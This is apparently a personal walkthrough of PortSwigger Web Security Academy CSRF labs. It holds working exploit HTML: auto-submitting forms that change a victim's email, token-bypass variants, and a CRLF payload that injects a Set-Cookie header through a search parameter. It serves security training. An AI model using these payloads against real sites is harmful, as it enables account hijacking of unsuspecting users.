# CSRF
## Lab-1: CSRF vulnerability with no defenses
<img width="1282" height="346" alt="image" src="https://github.com/user-attachments/assets/17faa5d1-cd71-4fcd-a02f-13379fadcdce" /><br>
### Soln:
**-> Login with the given creds and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<html>
    <body>
        <form action="https://0a6100f00402965480798ff900440054.web-security-academy.net/my-account/change-email" method="POST">
            <input type="hidden" name="email" value="aa@gmail.com" />
        </form>
        <script>
            document.forms[0].submit();
        </script>

    </body>
</html>
```
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-2: CSRF where token validation depends on request method
<img width="1238" height="372" alt="Screenshot 2026-12-07 185848" src="https://github.com/user-attachments/assets/6a6fdbb7-7f4e-4ca1-8b06-11c5911199f3" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<form class="change-email-form" name="email" action="https://0ac700f6045ce12180a00390005f00be.web-security-academy.net/my-account/change-email" method="GET">
          <input required type="email" name="email" value="fdgf@gmail.com">
          <input required type="hidden" name="csrf" value="JOdPxUAYfve87nIdk3kadPMFuoccPHX0">
</form>

<script>
        document.forms[0].submit();
</script>
```
**-> As it attempts to block CSRF attacks, so there will be a token validation so to skip that we use GET request** <br>
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-3: CSRF where token validation depends on token being present
<img width="1212" height="395" alt="image" src="https://github.com/user-attachments/assets/41fdd43a-9940-42eb-833d-b1b7fb426a3a" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
<form class="change-email-form" name="email" action="https://0a39008b04fb506d82e4f21500c100db.web-security-academy.net/my-account/change-email" method="POST">
      <input required type="email" name="email" value="cdads@gmail.com">
</form>

<script>
        document.forms[0].submit();
</script>
```
**-> As it depends on token being present so if it is there it checks and if it matches then it will allows u else if token is not present then it will allow u directly** <br>
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-4: CSRF where token is not tied to user session
<img width="1215" height="467" alt="image" src="https://github.com/user-attachments/assets/15afcc4a-3e45-4062-a447-ed496aeb3434" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br>
**-> Paste the exploit HTML into the "Body" section** <br>
```
 <form class="login-form" name="change-email-form" action="https://0ac7009f0378511880cd1c9400a6004e.web-security-academy.net/my-account/change-email" method="POST">
          
        <input required type="email" name="email" value="afgbfd@gmail.com">
        <input required type="hidden" name="csrf" value="kJqNN2CF3S0cmnt4i8StuGEWMrLXkY5r">
</form>

<script>
         document.forms[0].submit();
</script>
```
**-> As the token is not tied to user session which mean that the application maintains a global pool of tokens that it has issued and accepts any token that appears in this pool.. so the attacker can log in and give his Token where the application will validate it** <br>
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>

## Lab-5: CSRF where token is tied to non-session cookie
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email section** <br><br>

## Lab-6: CSRF where token is duplicated in cookie
<img width="1287" height="396" alt="image" src="https://github.com/user-attachments/assets/9d8ed7b3-f3b3-4978-9c07-c5c6de2cc2a7" /><br>
### Soln:
**-> Login with the given creds and open my account and go to the exploit server** <br>
**-> Now inspect that page in burp and check for the html template for the email** <br>
**-> As this lab CSRF where token is duplicated in cookie involves that some applications do not maintain any server-side record of tokens that have been issued, but instead duplicate each token within a cookie and a request parameter. When the subsequent request is validated, the application simply verifies that the token submitted in the request parameter matches the value submitted in the cookie.** <br>
**-> It mean that we need to find the request parameter and then set the cookie parameter inorder to send the csrf into it** <br>
<img width="1262" height="537" alt="image" src="https://github.com/user-attachments/assets/750ab26d-14dc-4123-afed-0dffd9959b73" /><br>
**-> There is a search param and tried texting hobbie and then inspected that in the burp and in response cookies i found that whatever the input in search is stored in set-cookie...** <br>
<img width="692" height="535" alt="image" src="https://github.com/user-attachments/assets/45fbe111-c884-4bb2-b2f0-544f5d7b37cf" /><br>
**-> which mean that we can now give craft a request with the search param by mentioning the set-cookie while inserting the csrf token in it** <br>
```
<form action="https://0afd000f048b92e3809f03a600fe0078.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="dfdfatergegeh@gmail.com">
      <input type="hidden" name="csrf" value="honeuZS1AT7kcoG6up9JjZNK67pV7wio">
    </form>
<img src="https://0afd000f048b92e3809f03a600fe0078.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=honeuZS1AT7kcoG6up9JjZNK67pV7wio%3b%20SameSite=None"
      onerror="document.forms[0].submit()">
  ```
**-> Once stored, deliver the exploit to victim** <br>
### The lab is solved ✅<br><br>



